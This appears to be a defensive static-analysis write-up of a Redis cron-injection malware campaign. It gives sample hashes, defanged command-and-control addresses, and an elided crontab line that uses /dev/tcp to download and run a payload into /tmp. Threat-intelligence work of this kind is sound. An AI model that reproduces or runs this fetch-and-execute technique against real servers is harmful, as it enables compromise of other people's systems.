# 78 - Redis: `/dev/tcp` cron fetching `GET /linux` (two C2) and an encrypted ELF

Static analysis only (2026-12-31). No sample was executed and no server was contacted.

Two crontab lines injected through Redis: `exec 6<>/dev/tcp/<ip>/<port> && echo -n 'GET /linux' ... /tmp/<random name> <long argument>`. Same technique as folder 67. The long argument is the bot configuration and is not published. The `redis_linux` binary (x86-64 ELF, 265 KB, no section headers, entry point outside the segments: custom packer or encryption) was not decrypted.

## Samples

| File | Size | SHA-256 |
|---|---|---|
| `1e55c0868ba93ba0_redis_x.sh` | 1018 B | `1e55c0868ba93ba0bdd001cf619a74925dc741fafa6518caf205569570723b38` |
| `f72b98c94f59066a_redis_x.sh` | 1044 B | `f72b98c94f59066a129fae72a0e66b24def76bc019c1701eb7a6725cf5600a59` |
| `be37c20ed840ef6f_redis_linux` | 264984 B | `be37c20ed840ef6f5dd8b5369ab22ae3c3e09f57a06fd955eeab48161291bb41` |

## IOCs (defanged)

- C2: `47[.]242[.]65[.]76:8347`, `43[.]130[.]248[.]217:6892` (`GET /linux`)
- Cron marker: random 10-character file name in `/tmp`

## Limits

Binaries are not published. Attacker secrets are redacted.
